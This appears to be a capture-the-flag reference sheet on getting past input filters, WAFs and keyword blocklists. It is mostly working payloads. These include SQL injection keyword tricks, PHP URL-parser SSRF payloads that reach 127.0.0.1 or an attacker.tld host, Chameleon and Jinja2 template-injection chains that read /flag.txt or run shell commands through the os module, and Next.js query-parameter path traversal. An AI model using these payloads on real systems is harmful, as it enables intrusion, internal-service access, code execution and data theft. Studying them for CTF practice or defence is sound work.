# Filter / WAF / keyword-blocklist bypass

A blocked payload means there's a **filter, not a wall**. First characterize it, then pick the matching bypass. Send the blocked token and read it back (error echo / reflected value) to see what the filter *did* to it.

## Characterize the filter
| Observation | Filter type | Bypass family |
|---|---|---|
| `UNION`→gone, `UnIoN`→survives | case-sensitive match | **case variation** |
| `union`→removed once, `ununionion`→`union` | single-pass substring strip | **double-writing / nesting** |
| `world`→`wld` (`or` removed), `ORDER`→`DER` | strips substring `or` | avoid the substring; case-flip if case-sensitive |
| space→blocked / collapses | whitespace filter | **alt whitespace / comments** |
| quote→blocked | quote filter | **no-quote injection** |
| whole request rejected | true WAF | encoding, chunking, param pollution |

## Case variation
`UnIoN SeLeCt`, `oR`, `aNd`, `SLeeP`. SQL keywords are case-insensitive to the engine but the filter may not be. **This is the #1 CTF filter bypass.** (BroncoCTF Forbidden Archives: `UnIoN SeLeCt` walked past a filter that only stripped the exact-case `union`/`select`.)

## Double-writing / nesting (single-pass strip)
If the filter deletes the keyword once and doesn't re-scan:
```
UNunionION   → (strip "union") → UNION
SELSELECTECT → SELECT
adminadmin (for "admin" strips)
oORr → oR
```

## Avoid the forbidden substring entirely
If it strips `or`, don't type `or`: use `||` (concat/OR in some engines), or restructure. Don't reference columns/keywords containing the substring (e.g. skip the `author` column if `or` is stripped — `auth**or**`). Pick another column that carries the data.

## Comments as separators (no-space / keyword-split)
```
UNION/**/SELECT/**/1
SEL/**/ECT               (MySQL: inline comment splits tokens)
/*!50000UNION*/          (MySQL versioned comment — executes)
```

## No-space bypass
```
%09 %0a %0b %0c %0d      (tab/newline/etc as whitespace)
UNION(SELECT(1))         (parentheses remove need for spaces)
/**/                     (comment as space)
```

## No-quote injection
When `'`/`"` are filtered but you're in numeric context, or to build strings:
```
0x666c6167               (hex literal = "flag" in MySQL)
char(102,108,97,103)     (SQLite/MySQL build string)
CHR(102)||CHR...         (PostgreSQL)
```

## No-comma bypass (UNION column building)
```
UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b   (MySQL)
substr(x,1,1) → substr(x FROM 1 FOR 1)             (PG/standard)
```

## Comment-terminator gotchas
- MySQL `--` needs a following whitespace: use `-- -` or `#`.
- SQLite/PG `--` works to end of line.
- If `--` itself is filtered, **balance** the trailing chars instead of commenting: close every open string/paren the app appended (`') UNION SELECT ...,'`).

## Encoding layers
Double URL-encode (`%2527` → `%27` → `'`) when a front proxy decodes once. Unicode/overlong forms (`％`, `′`) sometimes normalize past a filter into the real char. Try `Content-Type` swaps (JSON vs form) — filters often only inspect one.

## HTTP parameter pollution
`?q=UNION&q=SELECT` — some stacks concatenate or take last; can split a keyword across params the WAF sees separately.

## PHP URL-parser SSRF bypass (`filter_var` + `parse_url` host regex)
When PHP validates a URL with `filter_var($u, FILTER_VALIDATE_URL)` then checks the host with an **end-anchored** regex (`preg_match('/allowed\.com$/', parse_url($u)['host'])`) and hands the result to a fetcher, the validator and the fetcher disagree on what "the host" is. **This is a table lookup — never dig/nslookup or write a candidate harness to test it when you can read the source.** Pick by how the host is passed to curl/fetch:

| Sink hands to curl | Payload (host must END with the allowed suffix) | Why it works |
|---|---|---|
| `parse_url['host']` **only** (no scheme/path) — `CURLOPT_URL=$host` | `0://127.0.0.1:80,allowed.com:/` | `parse_url` keeps `127.0.0.1:80,allowed.com` as host (regex matches suffix); curl gets a bare host, defaults to `http://`, dials the **leading** `127.0.0.1`, drops the `,allowed.com` cruft. Junk scheme `0://` still passes `FILTER_VALIDATE_URL`. (HTB interstellar.) |
| Full URL to curl, host-regex only | `http://allowed.com@127.0.0.1/` | userinfo trick: `parse_url` host = `127.0.0.1` (fails a *suffix* regex) — use only if the regex is a substring/`strpos` match, not end-anchored. |
| Full URL, `strpos($host,'allowed.com')!==false` (substring, not anchored) | `http://allowed.com.attacker.tld/` or `http://127.0.0.1/allowed.com` (path) | substring appears in host or path without controlling the connect target. |
| `parse_url` fails / differs from libcurl's own parse | `http://127.0.0.1:80\@allowed.com/`, `http://allowed.com\t127.0.0.1/`, embedded `#`/`?`/`\` | libcurl and PHP split authority differently; enumerate `# ? \ @ , space` between target and suffix. The `,` (comma) case above is the reliable PHP-7 one. |

**Recognize it in source:** any `parse_url(...)['host']` feeding a network call where the guard is a regex/`preg_match` on that host. If the guard is end-anchored (`$`) and only the host (not scheme) reaches curl, reach straight for the comma payload. Then remember the SSRF often **forwards your session cookie + POST body** → use it to hit a `REMOTE_ADDR==127.0.0.1`-gated action as yourself (see `reference/bug-classes.md` SSRF).

## Chameleon (chameleon_flask) SSTI behind a character blocklist
Chameleon executes TAL attributes inside raw HTML, and `markdown.markdown()` passes raw
HTML through — so you don't need `${...}` interpolation (often the blocked syntax). If the
sink strips e.g. `$ # { } " _ .`:
- Reach code via a TAL attribute in an injected tag: `<b tal:content='python: EXPR'>x</b>`
- Single-quote the attribute (double quotes are commonly filtered; single usually aren't).
- Rebuild every banned character with `chr()`: to read `/flag.txt` (contains a filtered `.`)
  use `open(chr(47)+chr(102)+chr(108)+chr(97)+chr(103)+chr(46)+chr(116)+chr(120)+chr(116))`.
- Avoid `.`/`_` (no attribute access / dunders): `str(list(open(...)))` reads a file with
  zero dots — `list(fileobj)` yields lines, `str(...)` stringifies, all builtins, no attrs.
Full payload (no `$#{}"_.`): `<b tal:content='python: str(list(open(chr(47)+...+chr(116))))'>x</b>`

## The reject message is a free blocklist oracle
If a filter's error names WHAT it matched — `{"error":"...","rule":"globals"}`, `{"rule":"__"}`,
`{"rule":"/"}` — you don't have to guess the deny-list. Fire one word per request
(`globals builtins import os popen class mro system open read cat / flag ...`) and read the
`rule` back; the ones that pass echo unchanged. You map the entire blocklist in one pass,
then fragment only what's actually blocked.

## The filter usually hits your GENERATED shell command too, not just the template
On a Jinja2-SSTI-to-RCE where the SSTI deny-list also scans the command string you build:
you must dodge the SAME banned words twice. Template side: rebuild tokens with concat —
`"_"*2~"glo"~"bals"~"_"*2`, `"o"~"s"`, `"po"~"pen"`, `"re"~"ad"` (no literal `os`/`popen`/`read`).
Command side, when `/`, `cat`, `flag` are all banned:
- `/` → `cd private` (relative path, no slash)
- `cat` → `head` / `tac` / `nl` / `od -c` / `grep -a .` / `awk 1` / `more`
- `flag` → glob `*` or `*.txt` (shell expands it server-side; the literal never appears)
Also: `os` is already in `jinja2.utils` module globals, so `(lipsum|attr("_"*2~"glo"~"bals"~"_"*2))["o"~"s"]`
gives you the os module directly — no `__class__/__mro__/__subclasses__` walk needed.

## Node/Next Duplicate Query Params: Regex Stringifies, Array.includes Checks Exact Elements
In Next.js API routes, duplicate query params can make `query.x` an Array. If code expects a string, validations can disagree:

- `RegExp.test(query.x)` coerces the array with `Array.toString()`, joining elements with commas.
- `/^[0-9]+$/m` can pass if any line in that string is numeric, e.g. `id=1%0A&id=../../flag`.
- `query.x.includes("/")` on an Array checks for an exact element equal to `/`, not whether any element contains `/`.
- `query.x.includes("..")` likewise misses traversal substrings inside an element.

NextPath pattern: `id=1%0A&id=<traversal>` passed the regex and substring guard because the guard saw array semantics. If the sink appends a suffix and slices a fixed length, tune the normalized path with `/proc/<pid>/root/...` aliases until the suffix is cut off cleanly.
